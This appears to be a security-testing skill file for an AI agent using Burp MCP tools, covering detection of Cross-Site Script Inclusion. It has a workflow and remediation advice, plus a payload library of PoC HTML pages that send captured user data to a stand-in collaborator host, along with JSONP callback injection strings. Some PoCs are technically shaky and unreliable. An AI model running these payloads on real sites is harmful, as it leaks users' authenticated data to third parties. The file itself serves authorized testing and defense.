---
skill: cross-site-script-inclusion
name: Cross-Site Script Inclusion (XSSI) Testing
version: 1.0.0
category: client-side
severity: high
owasp: [A05:2021, A01:2021]
cwe: [CWE-346, CWE-200]
tags: [vapt, xssi, cors, jsonp, script-inclusion]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, auth_cookie, content_types]
outputs: [findings.json, poc/, evidence/]
---

# Cross-Site Script Inclusion (XSSI)

## Purpose
Detect cross-origin data leakage via `<script src>` inclusion of
authenticated endpoints — where user-specific data (JSON, JS) can be
read by an attacker-controlled page because the response is a valid
JavaScript file that includes sensitive data.

## When to Use
- Authenticated JSON/JS endpoints that don't set `X-Content-Type-Options:
  nosniff` and don't prefix responses.
- JSONP endpoints (`?callback=`).
- Endpoints returning `Content-Type: application/javascript` or
  `text/javascript` with sensitive data.
- "Config" endpoints returned to `<script>` tags by the app.
- Any endpoint whose response is loaded via `<script src>` in the app
  itself (indicating cross-origin inclusion was intended at some point).
- Endpoints returning arrays at top level (valid JS — classic XSSI).

## Preconditions & Signals
- Response is valid JS (starts with `[`, `{`, `"`, a number, or has
  a JSONP callback).
- No `X-Content-Type-Options: nosniff` header.
- No anti-XSSI prefix (`)]}',`, `while(1);`, `for(;;);`, `throw 1;`).
- No `Content-Disposition: attachment`.
- Cookie is sent with `SameSite=None` (or absent) and no CSRF token
  requirement.
- Endpoint returns user-specific data (email, tokens, balance, profile).

## Agent Workflow
1. **Enumerate authenticated JSON/JS endpoints** via `get_sitemap` and
   `get_proxy_history`. Focus on:
   - `/api/me`, `/api/user`, `/api/profile`, `/api/settings`,
     `/api/account`, `/api/notifications`, `/api/cart`, `/api/orders`
   - anything returning JSON arrays at top level
   - anything returning JSONP
   - anything with `Content-Type: application/javascript`
2. **Baseline** — send authenticated request, capture response headers
   and body. Note:
   - `Content-Type`
   - `X-Content-Type-Options`
   - `Content-Disposition`
   - `Access-Control-Allow-Origin`
   - `Vary`
   - Cookie flags (`SameSite`, `HttpOnly`, `Secure`)
3. **Check for anti-XSSI controls**:
   - Does the response start with `)]}',\n`, `while(1);`, `for(;;);`,
     `throw 1;`, `/**/`?
   - Is `Content-Type: application/json` and `X-Content-Type-Options:
     nosniff` set?
   - Is `Content-Disposition: attachment` set?
   - Is `SameSite=Lax` or `Strict` set on the session cookie?
4. **Classify**:
   - **Classic XSSI** — top-level array `[...]` or object `{...}` with
     no prefix, no nosniff → exploitable by script inclusion.
   - **JSONP XSSI** — `callback({...})` with attacker-controlled
     `callback` → exploitable if callback not restricted.
   - **Prefix-protected** — anti-XSSI prefix present → not exploitable
     (unless prefix itself is bypassable).
   - **nosniff-protected** — `X-Content-Type-Options: nosniff` → not
     exploitable by standard browsers.
   - **SameSite-protected** — `SameSite=Lax`/`Strict` → not exploitable
     cross-site (unless the attacker can serve from same-site).
5. **Confirm exploitability** — craft a PoC HTML page with
   `<script src="https://target/api/me">` and demonstrate data access
   (see PoC section).
6. **Check JSONP callback validation** — send `?callback=evil`,
   `?callback=alert`, `?callback=foo.bar`; observe if callback is
   reflected without validation.
7. **Check `SameSite=None`** — if the session cookie is
   `SameSite=None; Secure`, XSSI is exploitable cross-site.
8. **Evidence** — response headers/body, PoC HTML, browser console
   output showing data access.

## Payload Library

**PoC HTML — classic XSSI via prototype pollution**
```html
<script>
// Override Array constructor / prototype to capture data
var captured = [];
Object.defineProperty(Array.prototype, '0', {
  set: function(v) { captured.push(v); }
});
</script>
<script src="https://target.example/api/me"></script>
<script>
// captured now contains the leaked array elements
fetch('https://COLLAB/?c=' + btoa(JSON.stringify(captured)));
</script>
```

**PoC HTML — XSSI via top-level array (classic)**
```html
<script>
var arr = [];
// If the target returns `["secret1","secret2"]`, it's parsed as a
// valid JS array. Now we need a hook to read the array contents.
// Override the Array prototype's length or use Object.defineProperty.
</script>
<script src="https://target.example/api/list"></script>
```

**PoC HTML — XSSI via top-level JSON object (needs assignment)**
```html
<script>
// If target returns `{"key":"secret"}`, this is parsed as a block
// statement — usually a syntax error, but some engines interpret it.
// Use `Object.prototype` hooks to capture assigned values.
</script>
<script src="https://target.example/api/me"></script>
```

**PoC HTML — JSONP callback hijack**
```html
<script>
function evil(data) {
  fetch('https://COLLAB/?c=' + btoa(JSON.stringify(data)));
}
</script>
<script src="https://target.example/api/me?callback=evil"></script>
```

**PoC HTML — JSONP callback with arbitrary name**
```html
<script>
window.callback = function(data) {
  new Image().src = 'https://COLLAB/?c=' + btoa(JSON.stringify(data));
};
</script>
<script src="https://target.example/api/me?callback=callback"></script>
```

**PoC HTML — window.name exfil (JSONP)**
```html
<script>
function steal(data) {
  window.name = JSON.stringify(data);
  location = 'https://COLLAB/?c=' + btoa(window.name);
}
</script>
<script src="https://target.example/api/me?callback=steal"></script>
```

**PoC HTML — XSSI using Error / toString override**
```html
<script>
var leak = [];
Error.prototype.toString = function() {
  leak.push(this.message);
  return this.message;
};
</script>
<script src="https://target.example/api/me"></script>
```

**PoC HTML — XSSI via `import()` (dynamic import)**
```javascript
// If the endpoint returns valid ES module (rare, but possible)
import('https://target.example/api/me').then(m => {
  fetch('https://COLLAB/?c=' + btoa(JSON.stringify(m)));
});
```

**Testing the callback parameter for JSONP**
```
?callback=alert(1)
?callback=alert
?callback=evil
?callback=foo.bar
?callback=foo[bar]
?callback=constructor.constructor('alert(1)')()
?callback=__proto__
?callback=123
?callback=%0aalert(1)//
```

**Testing for anti-XSSI prefix**
```
Check response body starts with:
  )]}'
  while(1);
  for(;;);
  throw 1;
  /**/
  <!DOCTYPE
```

**Testing SameSite cookie behavior**
```http
Set-Cookie: session=...; SameSite=None; Secure  (exploitable cross-site)
Set-Cookie: session=...; SameSite=Lax; Secure   (not exploitable cross-site)
Set-Cookie: session=...; SameSite=Strict; Secure (not exploitable cross-site)
Set-Cookie: session=...; (absent)               (browser-dependent; may be exploitable)
```

**Testing nosniff**
```http
X-Content-Type-Options: nosniff  (blocks XSSI in modern browsers)
```

**Bypassing prefix via error-based leak**
```html
<script>
window.onerror = function(msg) { fetch('https://COLLAB/?e=' + btoa(msg)); };
</script>
<script src="https://target.example/api/me"></script>
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Top-level array/object response + no prefix + no nosniff | Classic XSSI exploitable |
| JSONP callback reflected without validation | JSONP XSSI exploitable |
| `SameSite=None; Secure` cookie + no prefix | Exploitable cross-site |
| `X-Content-Type-Options: nosniff` present | Not exploitable by standard browsers |
| Anti-XSSI prefix present | Not exploitable |
| `Content-Disposition: attachment` present | Not exploitable |
| Cookie `SameSite=Lax`/`Strict` + no prefix | Only same-site exploitable |

## False Positives
- Response is `Content-Type: application/json` + `nosniff` set → safe.
- Response starts with anti-XSSI prefix → safe.
- Cookie is `SameSite=Lax`/`Strict` → not cross-site exploitable.
- Endpoint requires custom header (e.g., `X-Requested-With`) that
  script inclusion cannot set → safe.
- Endpoint requires CSRF token → safe.
- Endpoint returns non-sensitive data → low impact.
- Response is valid JS but not user-specific → no leak.

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate authenticated
  JSON/JS endpoints and their response headers.
- `send_http1_request` to fetch each endpoint authenticated, capture
  `Content-Type`, `X-Content-Type-Options`, `Content-Disposition`,
  `Access-Control-Allow-Origin`, `Set-Cookie` flags.
- `set_active_editor_contents` for capturing headers for analysis.
- `send_burp_collaborator` for OOB exfil in PoC (when testing with
  a browser); `get_burp_collaborator_interactions` to confirm.
- Use the collaborator for the PoC HTML hosted on your own test server
  if needed.

## Reporting
Endpoint, response headers, classification (classic/JSONP/prefix/nosniff
protection), exploitability, PoC HTML, data leaked, impact (PII disclosure
cross-origin), CVSS.

## Remediation
- Set `X-Content-Type-Options: nosniff`.
- Use `Content-Type: application/json` (not `text/javascript`).
- Prefix JSON responses with `)]}',\n` (or `while(1);` / `for(;;);`).
- Set `Content-Disposition: attachment` for sensitive endpoints.
- Require a custom header (`X-Requested-With`) or CSRF token.
- Set session cookies `SameSite=Lax` or `Strict`.
- Restrict JSONP callbacks to an allowlist; preferably remove JSONP.
- Add `Vary: Cookie` and `Cache-Control: no-store`.

## Safety & Rules
- Authorized scope only.
- Use a test account; do not leak real user data.
- Do not host PoC on the client's domain.
- Use a canary token in collaborator, not real credentials.
- Clean up any test artifacts.
- Log every request.

## References
- OWASP: "Cross-Site Script Inclusion"
- CWE-346 / CWE-200
- PortSwigger: "Cross-site script inclusion (XSSI)"
- Sebastian Lekies et al.: "XSSI" research